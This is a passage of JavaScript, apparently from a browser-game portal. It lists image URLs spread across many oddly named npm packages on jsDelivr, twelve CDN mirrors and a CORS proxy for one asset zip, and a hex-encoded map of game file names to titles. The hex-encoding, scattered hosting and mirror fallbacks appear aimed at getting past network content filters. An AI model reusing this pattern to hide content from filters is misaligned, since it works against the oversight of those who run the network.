"https://cdn.jsdelivr.net/npm/tomato-for-potato/43bI.png", "https://cdn.jsdelivr.net/npm/tomato-for-potato/aVul.png", "https://cdn.jsdelivr.net/npm/tomato-for-potato/e6rZ.png", "https://cdn.jsdelivr.net/npm/tomato-for-potato/eLAP.png", "https://cdn.jsdelivr.net/npm/tomato-for-potato/onEJ.png", "https://cdn.jsdelivr.net/npm/tomato-for-potato/Q4Xb.png", "https://cdn.jsdelivr.net/npm/tomato-for-potato/xeby.png", "https://cdn.jsdelivr.net/npm/tomato-for-rain/8hvC.png", "https://cdn.jsdelivr.net/npm/tomato-for-rain/hBn6.png", "https://cdn.jsdelivr.net/npm/tomato-for-rain/MJ7v.png", "https://cdn.jsdelivr.net/npm/tomato-for-rain/QRAJ.png", "https://cdn.jsdelivr.net/npm/tomato-for-rain/T6bg.png", "https://cdn.jsdelivr.net/npm/tomato-for-rain/VY62.png", "https://cdn.jsdelivr.net/npm/tomato-for-rain/x62r.png", "https://cdn.jsdelivr.net/npm/tomato-for-rain/xwrc.png", "https://cdn.jsdelivr.net/npm/tomato-for-rain/XZWI.png", "https://cdn.jsdelivr.net/npm/kingsolarsystem/EEYC.png", "https://cdn.jsdelivr.net/npm/kingsolarsystem/K7SA.png", "https://cdn.jsdelivr.net/npm/kingsolarsystem/RUSQ.png", "https://cdn.jsdelivr.net/npm/kingsolarsystem/ZZNJ.png", "https://cdn.jsdelivr.net/npm/kingsolarsystem/tFdO.png", "https://cdn.jsdelivr.net/npm/kingsolarsystem/tH8F.png", "https://cdn.jsdelivr.net/npm/kingsolarsystem/vRLt.png", "https://cdn.jsdelivr.net/npm/kingsolarsystem/vgty.png", "https://cdn.jsdelivr.net/npm/saturn-solar-nice/4zrA.png", "https://cdn.jsdelivr.net/npm/saturn-solar-nice/TmeW.png", "https://cdn.jsdelivr.net/npm/saturn-solar-nice/22kc.png", "https://cdn.jsdelivr.net/npm/saturn-solar-nice/5Gwx.png", "https://cdn.jsdelivr.net/npm/saturn-solar-nice/bch3.png", "https://cdn.jsdelivr.net/npm/saturn-solar-nice/3yQR.png", "https://cdn.jsdelivr.net/npm/saturn-solar-nice/lTQ4.png", "https://cdn.jsdelivr.net/npm/saturn-solar-nice/WAqd.png", "https://cdn.jsdelivr.net/npm/saturn-solar-nice/tu9y.png", "https://cdn.jsdelivr.net/npm/birds-nice3/2kXu.png", "https://cdn.jsdelivr.net/npm/birds-nice3/2wz6.png", "https://cdn.jsdelivr.net/npm/birds-nice3/3XU2.png", "https://cdn.jsdelivr.net/npm/birds-nice3/6PXU.png", "https://cdn.jsdelivr.net/npm/birds-nice3/8r2o.png", "https://cdn.jsdelivr.net/npm/birds-nice3/EUnG.png", "https://cdn.jsdelivr.net/npm/birds-nice3/i5c6.png", "https://cdn.jsdelivr.net/npm/birds-nice3/PxTR.png", "https://cdn.jsdelivr.net/npm/birds-nice3/RpKl.png", "https://cdn.jsdelivr.net/npm/birds-ok9/1Pu7.png", "https://cdn.jsdelivr.net/npm/birds-ok9/5Phy.png", "https://cdn.jsdelivr.net/npm/birds-ok9/75WY.png", "https://cdn.jsdelivr.net/npm/birds-ok9/PGIb.png", "https://cdn.jsdelivr.net/npm/birds-ok9/PsD1.png", "https://cdn.jsdelivr.net/npm/birds-ok9/S6bV.png", "https://cdn.jsdelivr.net/npm/birds-ok9/X7ZU.png", "https://cdn.jsdelivr.net/npm/birds-ok9/dgFU.png", "https://cdn.jsdelivr.net/npm/birds-ok9/ngvJ.png", "https://cdn.jsdelivr.net/npm/birds-ok9/uCGK.png", "https://cdn.jsdelivr.net/npm/camping-sunset/BXvJ.png", "https://cdn.jsdelivr.net/npm/camping-sunset/cxdU.png", "https://cdn.jsdelivr.net/npm/camping-sunset/DS4E.png", "https://cdn.jsdelivr.net/npm/camping-sunset/dy45.png", "https://cdn.jsdelivr.net/npm/camping-sunset/EgPo.png", "https://cdn.jsdelivr.net/npm/camping-sunset/ID5n.png", "https://cdn.jsdelivr.net/npm/camping-sunset/oYHT.png", "https://cdn.jsdelivr.net/npm/camping-sunset/tOKn.png", "https://cdn.jsdelivr.net/npm/camping-sunset/U0R1.png", "https://cdn.jsdelivr.net/npm/camping-sunset/u5Re.png", "https://cdn.jsdelivr.net/npm/camping-sunset/X8R2.png", "https://cdn.jsdelivr.net/npm/pepper-green4/4IG7.png", "https://cdn.jsdelivr.net/npm/pepper-green4/8DH4.png", "https://cdn.jsdelivr.net/npm/pepper-green4/9BvI.png", "https://cdn.jsdelivr.net/npm/pepper-green4/DE9F.png", "https://cdn.jsdelivr.net/npm/pepper-green4/KHnO.png", "https://cdn.jsdelivr.net/npm/pepper-green4/kWNk.png", "https://cdn.jsdelivr.net/npm/pepper-green4/Mlqz.png", "https://cdn.jsdelivr.net/npm/pepper-green4/PivU.png", "https://cdn.jsdelivr.net/npm/pepper-green4/RX1C.png", "https://cdn.jsdelivr.net/npm/pepper-green4/TE1w.png", "https://cdn.jsdelivr.net/npm/pepper-green4/Xfwc.png", "https://cdn.jsdelivr.net/npm/pepperpurple/1S8S.png", "https://cdn.jsdelivr.net/npm/pepperpurple/c1Q4.png", "https://cdn.jsdelivr.net/npm/pepperpurple/epzN.png", "https://cdn.jsdelivr.net/npm/pepperpurple/fC8o.png", "https://cdn.jsdelivr.net/npm/pepperpurple/iNwU.png", "https://cdn.jsdelivr.net/npm/pepperpurple/iRLB.png", "https://cdn.jsdelivr.net/npm/pepperpurple/L73i.png", "https://cdn.jsdelivr.net/npm/pepperpurple/sJpn.png", "https://cdn.jsdelivr.net/npm/pepperpurple/SY3Q.png", "https://cdn.jsdelivr.net/npm/pepperpurple/Xuab.png", "https://cdn.jsdelivr.net/npm/pepperpurple/zHf2.png", "https://cdn.jsdelivr.net/npm/pepperpurple/Zsca.png", "https://cdn.jsdelivr.net/npm/sunny-apples/5S81.png", "https://cdn.jsdelivr.net/npm/sunny-apples/5xhR.png", "https://cdn.jsdelivr.net/npm/sunny-apples/a3rN.png", "https://cdn.jsdelivr.net/npm/sunny-apples/ftkz.png", "https://cdn.jsdelivr.net/npm/sunny-apples/HWnQ.png", "https://cdn.jsdelivr.net/npm/sunny-apples/JFba.png", "https://cdn.jsdelivr.net/npm/sunny-apples/jQ44.png", "https://cdn.jsdelivr.net/npm/sunny-apples/jRd1.png", "https://cdn.jsdelivr.net/npm/sunny-apples/kIKt.png", "https://cdn.jsdelivr.net/npm/sunny-apples/m2Tw.png", "https://cdn.jsdelivr.net/npm/sunny-apples/o6w9.png", "https://cdn.jsdelivr.net/npm/sunny-apples/WCuf.png", "https://cdn.jsdelivr.net/npm/sunny-apples/x8RZ.png", "https://cdn.jsdelivr.net/npm/sunny-apples/YKNZ.png", "https://cdn.jsdelivr.net/npm/baseball-garden/1IGu.png", "https://cdn.jsdelivr.net/npm/baseball-garden/385R.png", "https://cdn.jsdelivr.net/npm/baseball-garden/aInO.png", "https://cdn.jsdelivr.net/npm/baseball-garden/cupJ.png", "https://cdn.jsdelivr.net/npm/baseball-garden/DJaX.png", "https://cdn.jsdelivr.net/npm/baseball-garden/F4m4.png", "https://cdn.jsdelivr.net/npm/baseball-garden/fTzE.png", "https://cdn.jsdelivr.net/npm/baseball-garden/kFMn.png", "https://cdn.jsdelivr.net/npm/baseball-garden/LXoU.png", "https://cdn.jsdelivr.net/npm/baseball-garden/nLnP.png", "https://cdn.jsdelivr.net/npm/baseball-garden/rFqJ.png", "https://cdn.jsdelivr.net/npm/baseball-garden/syJm.png", "https://cdn.jsdelivr.net/npm/baseball-garden/ufku.png", "https://cdn.jsdelivr.net/npm/baseball-garden/vfdD.png", "https://cdn.jsdelivr.net/npm/baseball-garden/yJdQ.png", "https://cdn.jsdelivr.net/npm/baseball-garden2/a0wu.png", "https://cdn.jsdelivr.net/npm/baseball-garden2/a5Zs.png", "https://cdn.jsdelivr.net/npm/baseball-garden2/bmr8.png", "https://cdn.jsdelivr.net/npm/baseball-garden2/buMS.png", "https://cdn.jsdelivr.net/npm/baseball-garden2/e5QZ.png", "https://cdn.jsdelivr.net/npm/baseball-garden2/GZQZ.png", "https://cdn.jsdelivr.net/npm/baseball-garden2/Ic2c.png", "https://cdn.jsdelivr.net/npm/baseball-garden2/LnUI.png", "https://cdn.jsdelivr.net/npm/baseball-garden2/m5vB.png", "https://cdn.jsdelivr.net/npm/baseball-garden2/MMm7.png", "https://cdn.jsdelivr.net/npm/baseball-garden2/naCJ.png", "https://cdn.jsdelivr.net/npm/baseball-garden2/nqxN.png", "https://cdn.jsdelivr.net/npm/baseball-garden2/p2WB.png", "https://cdn.jsdelivr.net/npm/baseball-garden2/rlC7.png", "https://cdn.jsdelivr.net/npm/baseball-garden2/TKBp.png", "https://cdn.jsdelivr.net/npm/baseball-garden2/Yy0M.png", "https://cdn.jsdelivr.net/npm/earth-spaceship/0W4T.png", "https://cdn.jsdelivr.net/npm/earth-spaceship/1u3m.png", "https://cdn.jsdelivr.net/npm/earth-spaceship/1uFp.png", "https://cdn.jsdelivr.net/npm/earth-spaceship/4BcA.png", "https://cdn.jsdelivr.net/npm/earth-spaceship/8d9a.png", "https://cdn.jsdelivr.net/npm/earth-spaceship/9il5.png", "https://cdn.jsdelivr.net/npm/earth-spaceship/b61k.png", "https://cdn.jsdelivr.net/npm/earth-spaceship/ct1u.png", "https://cdn.jsdelivr.net/npm/earth-spaceship/dxVg.png", "https://cdn.jsdelivr.net/npm/earth-spaceship/hEbO.png", "https://cdn.jsdelivr.net/npm/earth-spaceship/HhCS.png", "https://cdn.jsdelivr.net/npm/earth-spaceship/IzTk.png", "https://cdn.jsdelivr.net/npm/earth-spaceship/LOYS.png", "https://cdn.jsdelivr.net/npm/earth-spaceship/M1hH.png", "https://cdn.jsdelivr.net/npm/earth-spaceship/mIoU.png", "https://cdn.jsdelivr.net/npm/earth-spaceship/ppgO.png", "https://cdn.jsdelivr.net/npm/earth-spaceship/Tj36.png", "https://cdn.jsdelivr.net/npm/earth-spaceship/xaID.png", "https://cdn.jsdelivr.net/npm/earth-spaceship/XjCw.png", "https://cdn.jsdelivr.net/npm/earth-spaceship/xPGM.png", "https://cdn.jsdelivr.net/npm/earth-spaceship/ZLkf.png", "https://cdn.jsdelivr.net/npm/alien-planets/6lcK.png", "https://cdn.jsdelivr.net/npm/alien-planets/8M1U.png", "https://cdn.jsdelivr.net/npm/alien-planets/9tgY.png", "https://cdn.jsdelivr.net/npm/alien-planets/B2bG.png", "https://cdn.jsdelivr.net/npm/alien-planets/BahU.png", "https://cdn.jsdelivr.net/npm/alien-planets/ecl2.png", "https://cdn.jsdelivr.net/npm/alien-planets/fCun.png", "https://cdn.jsdelivr.net/npm/alien-planets/fhp8.png", "https://cdn.jsdelivr.net/npm/alien-planets/FphU.png", "https://cdn.jsdelivr.net/npm/alien-planets/G65R.png", "https://cdn.jsdelivr.net/npm/alien-planets/Gf9p.png", "https://cdn.jsdelivr.net/npm/alien-planets/GLz8.png", "https://cdn.jsdelivr.net/npm/alien-planets/HqaM.png", "https://cdn.jsdelivr.net/npm/alien-planets/iJZV.png", "https://cdn.jsdelivr.net/npm/alien-planets/iXW4.png", "https://cdn.jsdelivr.net/npm/alien-planets/J09H.png", "https://cdn.jsdelivr.net/npm/alien-planets/j69j.png", "https://cdn.jsdelivr.net/npm/alien-planets/JHtQ.png", "https://cdn.jsdelivr.net/npm/alien-planets/jZap.png", "https://cdn.jsdelivr.net/npm/alien-planets/koMa.png", "https://cdn.jsdelivr.net/npm/alien-planets/kYQO.png", "https://cdn.jsdelivr.net/npm/alien-planets/lzP5.png", "https://cdn.jsdelivr.net/npm/alien-planets/meF4.png", "https://cdn.jsdelivr.net/npm/alien-planets/oHNu.png", "https://cdn.jsdelivr.net/npm/alien-planets/oJRu.png", "https://cdn.jsdelivr.net/npm/alien-planets/omPC.png", "https://cdn.jsdelivr.net/npm/alien-planets/ougE.png", "https://cdn.jsdelivr.net/npm/alien-planets/PBM3.png", "https://cdn.jsdelivr.net/npm/alien-planets/qFsj.png", "https://cdn.jsdelivr.net/npm/alien-planets/rjGr.png", "https://cdn.jsdelivr.net/npm/alien-planets/Rm8s.png", "https://cdn.jsdelivr.net/npm/alien-planets/sqGn.png", "https://cdn.jsdelivr.net/npm/alien-planets/v9dP.png", "https://cdn.jsdelivr.net/npm/alien-planets/v9Iw.png", "https://cdn.jsdelivr.net/npm/crown-snakes/0yoz.png", "https://cdn.jsdelivr.net/npm/crown-snakes/11ur.png", "https://cdn.jsdelivr.net/npm/crown-snakes/1hPx.png", "https://cdn.jsdelivr.net/npm/crown-snakes/5m19.png", "https://cdn.jsdelivr.net/npm/crown-snakes/6oY4.png", "https://cdn.jsdelivr.net/npm/crown-snakes/6tww.png", "https://cdn.jsdelivr.net/npm/crown-snakes/bFj4.png", "https://cdn.jsdelivr.net/npm/crown-snakes/Bfro.png", "https://cdn.jsdelivr.net/npm/crown-snakes/bIqu.png", "https://cdn.jsdelivr.net/npm/crown-snakes/bjrZ.png", "https://cdn.jsdelivr.net/npm/crown-snakes/CdFg.png", "https://cdn.jsdelivr.net/npm/crown-snakes/cGyK.png", "https://cdn.jsdelivr.net/npm/crown-snakes/CpvQ.png", "https://cdn.jsdelivr.net/npm/crown-snakes/D164.png", "https://cdn.jsdelivr.net/npm/crown-snakes/d3Z6.png", "https://cdn.jsdelivr.net/npm/crown-snakes/EiWP.png", "https://cdn.jsdelivr.net/npm/crown-snakes/EXCK.png", "https://cdn.jsdelivr.net/npm/crown-snakes/FP95.png", "https://cdn.jsdelivr.net/npm/crown-snakes/j3Ui.png", "https://cdn.jsdelivr.net/npm/crown-snakes/JhsO.png", "https://cdn.jsdelivr.net/npm/crown-snakes/KBu9.png", "https://cdn.jsdelivr.net/npm/crown-snakes/KzM3.png", "https://cdn.jsdelivr.net/npm/crown-snakes/l1u1.png", "https://cdn.jsdelivr.net/npm/crown-snakes/mCQ1.png", "https://cdn.jsdelivr.net/npm/crown-snakes/NYkE.png", "https://cdn.jsdelivr.net/npm/crown-snakes/O2fu.png", "https://cdn.jsdelivr.net/npm/crown-snakes/OkUr.png", "https://cdn.jsdelivr.net/npm/crown-snakes/OLUa.png", "https://cdn.jsdelivr.net/npm/crown-snakes/PD0o.png", "https://cdn.jsdelivr.net/npm/crown-snakes/pltq.png", "https://cdn.jsdelivr.net/npm/crown-snakes/RnbM.png", "https://cdn.jsdelivr.net/npm/crown-snakes/ro1p.png", "https://cdn.jsdelivr.net/npm/crown-snakes/SHn3.png", "https://cdn.jsdelivr.net/npm/crown-snakes/sKjJ.png", "https://cdn.jsdelivr.net/npm/crown-snakes/V9qq.png", "https://cdn.jsdelivr.net/npm/crown-snakes/vE0B.png", "https://cdn.jsdelivr.net/npm/crown-snakes/X1y7.png", "https://cdn.jsdelivr.net/npm/crown-snakes/xe3U.png", "https://cdn.jsdelivr.net/npm/crown-snakes/XPfz.png", "https://cdn.jsdelivr.net/npm/crown-snakes/zOb8.png", "https://cdn.jsdelivr.net/npm/recycle-snow/ljJP.png", "https://cdn.jsdelivr.net/npm/recycle-snow/x61r.png"];
let urls2 = {
		0: "https://cdn.jsdelivr.net/npm/detailed-art/coversv5.zip",
		1: "https://fastly.jsdelivr.net/npm/detailed-art/coversv5.zip",
		2: "https://quantil.jsdelivr.net/npm/detailed-art/coversv5.zip",
		3: "https://gcore.jsdelivr.net/npm/detailed-art/coversv5.zip",
		4: "https://originfastly.jsdelivr.net/npm/detailed-art/coversv5.zip",
		5: "https://testingcf.jsdelivr.net/npm/detailed-art/coversv5.zip",
		6: "https://jsdelivr.b-cdn.net/npm/detailed-art/coversv5.zip",
		
		7: "https://unpkg.com/detailed-art/coversv5.zip",
		8: "https://cors-any.fotor.com/https://cdn.jsdelivr.net/npm/detailed-art@1.0.0/coversv5.zip",
		9: "https://cdn.jsdmirror.com/npm/detailed-art/coversv5.zip",
		10: "https://cdn.jsdmirror.cn/npm/detailed-art/coversv5.zip",
		11: "https://cdn.statically.io/npm/detailed-art/coversv5.zip"

}

  
const g_Names = r("7B0D0A20202020226F766F322E68746D6C223A20224F764F2032222C0D0A20202020227061706572696F322E68746D223A202250617065722E696F2032222C0D0A2020202022726574726F626F776C2E68746D6C223A2022526574726F20426F776C222C0D0A2020202022323034382E68746D6C223A202232303438222C0D0A202020202261676172696F6C6974652E68746D6C223A2022416761722E696F204C697465222C0D0A20202020226261736B657462616C6C73746172732E68746D6C223A20224261736B657462616C6C205374617273222C0D0A20202020226261736B657472616E646F6D2E68746D6C223A20224261736B65742052616E646F6D222C0D0A2020202022626974706C616E65732E68746D223A202242697420506C616E6573222C0D0A2020202022626F78696E6772616E646F6D2E68746D223A2022426F78696E672052616E646F6D222C0D0A2020202022636C7573746572727573682E68746D6C223A2022436C75737465722052757368222C0D0A2020202022636F6F6B6965636C69636B65722E68746D223A2022436F6F6B696520436C69636B6572222C0D0A20202020226472656164686561647061726B6F75722E68746D223A2022447265616468656164205061726B6F7572222C0D0A20202020226472696674626F73732E68746D223A2022447269667420426F7373222C0D0A202020202264726976656D61642E68746D223A20224472697665204D6164222C0D0A2020202022656C6173746963666163652E68746D223A2022456C61737469632046616365222C0D0A2020202022666C61707079626972642E68746D6C223A2022466C617070792042697264222C0D0A20202020226C6576656C646576696C2E68746D6C223A20224C6576656C20446576696C222C0D0A0D0A2020202022726574726F70696E67706F6E672E68746D6C223A2022526574726F2050696E6720506F6E67222C0D0A2020202022736F6363657272616E646F6D2E68746D223A2022536F636365722052616E646F6D222C0D0A2020202022737461636B2E68746D6C223A2022537461636B222C0D0A2020202022766F6C6C657972616E646F6D2E68746D6C223A2022566F6C6C65792052616E646F6D222C0D0A2020202022657363617065726F61642E68746D6C223A202245736361706520526F6164222C0D0A20202020226576696C676C697463682E68746D6C223A20224576696C20476C69746368222C0D0A202020202266727569746E696E6A612E68746D6C223A20224672756974204E696E6A61222C0D0A202020202267656F6D65747279646173682E68746D6C223A202247656F6D657472792044617368222C0D0A20202020226F766F2E68746D6C223A20224F764F222C0D0A0D0A2020202022737469636B6D616E686F6F6B2E68746D6C223A2022537469636B6D616E20486F6F6B222C0D0A2020202022766578362E68746D223A20225665782036222C0D0A2020202022766578372E68746D223A20225665782037222C0D0A2020202022766578382E68746D223A20225665782038222C0D0A20202020226D6F746F78336D2E68746D223A20224D6F746F2058334D222C0D0A20202020226D6F746F78336D322E68746D6C223A20224D6F746F2058334D2032222C0D0A20202020226D6F746F78336D332E68746D6C223A20224D6F746F2058334D2033222C0D0A0D0A202020202274696D6573686F6F746572322E68746D6C223A202254696D652053686F6F7465722032222C0D0A202020202274696D6573686F6F746572332E68746D223A202254696D652053686F6F7465722033222C0D0A2020202022657363617065726F6164322E68746D6C223A202245736361706520526F61642032222C0D0A2020202022746865726569736E6F672E68746D6C223A20225468657265204973204E6F2047616D65222C0D0A0D0A2020202022736C6F70652E68746D6C223A2022536C6F7065222C0D0A2020202022686F6C65696F2E68746D6C223A2022486F6C652E696F222C0D0A2020202022746F6D626F667468656D61736B2E68746D223A2022546F6D62206F6620746865204D61736B222C0D0A0D0A2020202022736E6F77726F61642E68746D223A2022536E6F7720526F6164222C0D0A2020202022736E6F7772696465722E68746D223A2022536E6F77205269646572222C0D0A20202020226765746177617973686F6F746F75742E68746D223A2022476574617761792053686F6F746F7574222C0D0A0D0A2020202022726F6F66746F70736E69706572732E68746D223A2022526F6F66746F7020536E6970657273222C0D0A2020202022736D36342E68746D6C223A20225375706572204D6172696F203634222C0D0A202020202274656D706C6572756E322E68746D223A202254656D706C652052756E2032222C0D0A202020202274756E6E656C727573682E68746D6C223A202254756E6E656C2052757368222C0D0A2020202022706F6C79747261636B2E68746D6C223A2022506F6C79747261636B222C0D0A0D0A2020202022747562656A756D706572732E68746D6C223A202254756265204A756D70657273222C0D0A2020202022312E382E68746D6C223A2022312E38222C0D0A2020202022737061636577617665732E68746D6C223A20225370616365205761766573222C0D0A20202020226D6F6E6B65796D6172742E68746D223A20224D6F6E6B6579204D617274222C0D0A0D0A2020202022726F6F66746F70736E6970657273322E68746D6C223A2022526F6F66746F7020536E69706572732032222C0D0A20202020226573636170696E67746865707269736F6E2E68746D6C223A20224573636170696E672074686520507269736F6E222C0D0A2020202022626C6F636B79736E616B65732E68746D6C223A2022426C6F636B7920536E616B6573222C0D0A2020202022627265616B696E6774686562616E6B2E68746D6C223A2022427265616B696E67207468652042616E6B222C0D0A202020202263726F737379726F61642E68746D223A202243726F73737920526F6164222C0D0A20202020226A756D70696E677368656C6C2E68746D6C223A20224A756D70696E67205368656C6C222C0D0A0D0A2020202022316F6E3174656E6E69732E68746D6C223A2022312D6F6E2D312054656E6E6973222C0D0A202020202266756E6E7973686F6F746572322E68746D6C223A202246756E6E792053686F6F7465722032222C0D0A2020202022316F6E31736F636365722E68746D6C223A2022312D6F6E2D3120536F63636572222C0D0A0D0A2020202022686F7573656F6668617A617264732E68746D6C223A2022486F757365206F662048617A61726473222C0D0A20202020227061706173667265657A657269612E68746D6C223A202250617061277320467265657A65726961222C0D0A2020202022706170617370697A7A657269612E68746D6C223A20225061706127732050697A7A65726961222C0D0A202020202270617061737461636F6D69612E68746D6C223A2022506170612773205461636F204D6961222C0D0A202020202266697265626F79616E6477617465726769726C2E68746D6C223A202246697265626F7920616E642057617465726769726C222C0D0A0D0A2020202022626C6F6F6E735444332E68746D6C223A2022426C6F6F6E732054442033222C0D0A20202020226475636B6C6966652E68746D6C223A20224475636B204C696665222C0D0A20202020226475636B6C696665322E68746D6C223A20224475636B204C6966652032222C0D0A20202020226475636B6C696665332E68746D6C223A20224475636B204C6966652033222C0D0A2020202022726167646F6C6C617263686572732E68746D223A2022526167646F6C6C2041726368657273222C0D0A2020202022626C6F6F6E7354442E68746D6C223A2022426C6F6F6E73205444222C0D0A2020202022626C6F6F6E735444322E68746D6C223A2022426C6F6F6E732054442032222C0D0A0D0A2020202022726964646C657363686F6F6C2E68746D6C223A2022526964646C65205363686F6F6C222C0D0A2020202022726964646C657472616E736665722E68746D6C223A2022526964646C65205472616E73666572222C0D0A2020202022726964646C657472616E73666572322E68746D6C223A2022526964646C65205472616E736665722032222C0D0A0D0A2020202022726964646C657363686F6F6C332E68746D6C223A2022526964646C65205363686F6F6C2033222C0D0A2020202022726964646C657363686F6F6C342E68746D6C223A2022526964646C65205363686F6F6C2034222C0D0A2020202022726964646C657363686F6F6C352E68746D6C223A2022526964646C65205363686F6F6C2035222C0D0A2020202022726964646C657363686F6F6C322E68746D6C223A2022526964646C65205363686F6F6C2032222C0D0A0D0A202020202272756E332E68746D6C223A202252756E2033222C0D0A2020202022736F6363657262726F732E68746D6C223A2022536F636365722042726F73222C0D0A2020202022737072756E6B692E68746D6C223A2022537072756E6B69222C0D0A2020202022747261707468656361742E68746D6C223A2022547261702074686520436174222C0D0A202020202268696C6C636C696D62726163696E676C6974652E68746D6C223A202248696C6C20436C696D6220526163696E67204C697465222C0D0A2020202022706F752E68746D6C223A2022506F75222C0D0A0D0A20202020226772616E6E792E68746D6C223A20224772616E6E79222C0D0A20202020226261736B657462726F732E68746D6C223A20224261736B65742042726F73222C0D0A0D0A20202020226475636B6C696665342E68746D6C223A20224475636B204C6966652034222C0D0A2020202022666F6F7462616C6C62726F732E68746D6C223A2022466F6F7462616C6C2042726F73222C0D0A20202020226269746C6966652E68746D6C223A20224269744C696665222C0D0A0D0A2020202022626F756E63796D6F746F72732E68746D6C223A2022426F756E6379204D6F746F7273222C0D0A2020202022312E31322E68746D6C223A2022312E3132222C0D0A0D0A2020202022627562626C6573686F6F7465722E68746D6C223A2022427562626C652053686F6F746572222C0D0A202020202274656D706C656F66626F6F6D2E68746D6C223A202254656D706C65206F6620426F6F6D222C0D0A20202020227465727269746F7269616C696F2E68746D6C223A20225465727269746F7269616C2E696F222C0D0A202020202262616C6469736261736963732E68746D6C223A202242616C6469277320426173696373222C0D0A0D0A2020202022616765736F66636F6E666C6963742E68746D6C223A202241676573206F6620436F6E666C696374222C0D0A202020202272656462616C6C34766F6C322E68746D6C223A20225265642042616C6C203420566F6C2E2032222C0D0A202020202272656462616C6C34766F6C332E68746D6C223A20225265642042616C6C203420566F6C2E2033222C0D0A202020202272656462616C6C34766F6C312E68746D6C223A20225265642042616C6C203420566F6C2E2031222C0D0A0D0A2020202022776F726C64736861726465737467616D65332E68746D6C223A2022576F726C64277320486172646573742047616D652033222C0D0A20202020227061726B696E6766757279322E68746D6C223A20225061726B696E6720467572792032222C0D0A202020202277656265636F6D657768617477656265686F6C642E68746D6C223A20225765204265636F6D652057686174205765204265686F6C64222C0D0A2020202022616D6F6E6775732E68746D6C223A2022416D6F6E67205573222C0D0A2020202022776F726C64736861726465737467616D652E68746D6C223A2022576F726C64277320486172646573742047616D65222C0D0A20202020227061726B696E67667572792E68746D6C223A20225061726B696E672046757279222C0D0A2020202022776F726C64736861726465737467616D65322E68746D6C223A2022576F726C64277320486172646573742047616D652032222C0D0A20202020227061726B696E6766757279332E68746D6C223A20225061726B696E6720467572792033222C0D0A0D0A2020202022626164706967676965732E68746D6C223A20224261642050696767696573222C0D0A202020202266697265626F79616E6477617465726769726C322E68746D6C223A202246697265626F7920616E642057617465726769726C2032222C0D0A20202020227069636F737363686F6F6C2E68746D6C223A20225069636F2773205363686F6F6C222C0D0A202020202266697265626F79616E6477617465726769726C332E68746D6C223A202246697265626F7920616E642057617465726769726C2033222C0D0A2020202022626164696365637265616D2E68746D6C223A2022426164204963652D437265616D222C0D0A202020202266697265626F79616E6477617465726769726C342E68746D6C223A202246697265626F7920616E642057617465726769726C2034222C0D0A202020202231326D696E69626174746C65732E68746D6C223A20223132204D696E69426174746C6573222C0D0A0D0A2020202022617765736F6D6574616E6B73322E68746D6C223A2022417765736F6D652054616E6B732032222C0D0A2020202022617765736F6D6574616E6B732E68746D6C223A2022417765736F6D652054616E6B73222C0D0A202020202266616E637970616E7473616476656E747572652E68746D6C223A202246616E63792050616E747320416476656E74757265222C0D0A202020202266616E637970616E7473616476656E74757265322E68746D6C223A202246616E63792050616E747320416476656E747572652032222C0D0A2020202022616E67727962697264732E68746D6C223A2022416E677279204269726473222C0D0A0D0A2020202022626F62746865726F62626572322E68746D6C223A2022426F622074686520526F626265722032222C0D0A2020202022626F62746865726F62626572352E68746D6C223A2022426F622074686520526F626265722035222C0D0A20202020226861707079776865656C732E68746D6C223A2022486170707920576865656C73222C0D0A2020202022626F62746865726F626265722E68746D6C223A2022426F622074686520526F62626572222C0D0A0D0A20202020227375627761797375726665727373616E6672616E636973636F2E68746D6C223A202253756277617920537572666572732053616E204672616E636973636F222C0D0A20202020226C6561726E746F666C79332E68746D6C223A20224C6561726E20746F20466C792033222C0D0A0D0A20202020226A65747061636B6A6F79726964652E68746D6C223A20224A65747061636B204A6F7972696465222C0D0A2020202022616E677279626972647373706163652E68746D6C223A2022416E677279204269726473205370616365222C0D0A20202020226167656F66776172322E68746D6C223A2022416765206F66205761722032222C0D0A0D0A2020202022726F636B6574736F6363657264657262792E68746D6C223A2022526F636B657420536F63636572204465726279222C0D0A2020202022736D36332E68746D6C223A20225375706572204D6172696F203633222C0D0A0D0A202020202266756E6E79626174746C65322E68746D6C223A202246756E6E7920426174746C652032222C0D0A202020202266756E6E79626174746C652E68746D6C223A202246756E6E7920426174746C65222C0D0A2020202022737562776179737572666572736265696A696E672E68746D6C223A20225375627761792053757266657273204265696A696E67222C0D0A0D0A20202020226C6561726E746F666C79322E68746D6C223A20224C6561726E20746F20466C792032222C0D0A20202020226C6561726E746F666C792E68746D6C223A20224C6561726E20746F20466C79222C0D0A202020202273756277617973757266657273686176616E612E68746D6C223A2022537562776179205375726665727320486176616E61222C0D0A0D0A20202020226261636F6E6D61796469652E68746D6C223A20224261636F6E204D617920446965222C0D0A2020202022426574615F312E332E68746D6C223A20224265746120312E33222C0D0A202020202263616E647963727573682E68746D6C223A202243616E6479204372757368222C0D0A202020202263686573732E68746D6C223A20224368657373222C0D0A2020202022636972636C6F4F2E68746D6C223A2022636972636C6F4F222C0D0A2020202022636972636C6F4F322E68746D6C223A2022636972636C6F4F2032222C0D0A2020202022676F6F676C6564696E6F2E68746D6C223A2022476F6F676C652044696E6F222C0D0A2020202022496E6465762E68746D6C223A2022496E646576222C0D0A20202020226D696E65737765657065722E68746D6C223A20224D696E6573776565706572222C0D0A20202020226D6F6E73746572747261636B732E68746D6C223A20224D6F6E7374657220547261636B73222C0D0A20202020227061636D616E2E68746D6C223A20225061632D4D616E222C0D0A2020202022726574726F626F776C636F6C6C6567652E68746D6C223A2022526574726F20426F776C20436F6C6C656765222C0D0A202020202273616E6467616D652E68746D6C223A202253616E642047616D65222C0D0A20202020227374617465696F2E68746D6C223A202253746174652E696F222C0D0A20202020227461672E68746D6C223A2022546167222C0D0A202020202274696E7966697368696E672E68746D6C223A202254696E792046697368696E67222C0D0A2020202022756E696379636C656865726F2E68746D6C223A2022556E696379636C65204865726F222C0D0A20202020226167656F667761722E68746D6C223A2022416765206F6620576172222C0D0A0D0A2020202022626C6F6F6E735444352E68746D6C223A2022426C6F6F6E732054442035222C0D0A2020202022312E352E68746D6C223A2022312E35222C0D0A2020202022766578352E68746D6C223A20225665782035222C0D0A2020202022626C6F6F6E735444342E68746D6C223A2022426C6F6F6E732054442034222C0D0A2020202022416C7068615F312E322E362E68746D6C223A2022416C70686120312E322E36222C0D0A0D0A2020202022776865656C79322E68746D6C223A2022576865656C792032222C0D0A2020202022776865656C792E68746D6C223A2022576865656C79222C0D0A202020202270696E67706F6E676368616F732E68746D6C223A202250696E6720506F6E67204368616F73222C0D0A2020202022776865656C79332E68746D6C223A2022576865656C792033222C0D0A0D0A2020202022626C6F786F727A2E68746D6C223A2022426C6F786F727A222C0D0A2020202022646164697368322E68746D6C223A20224461646973682032222C0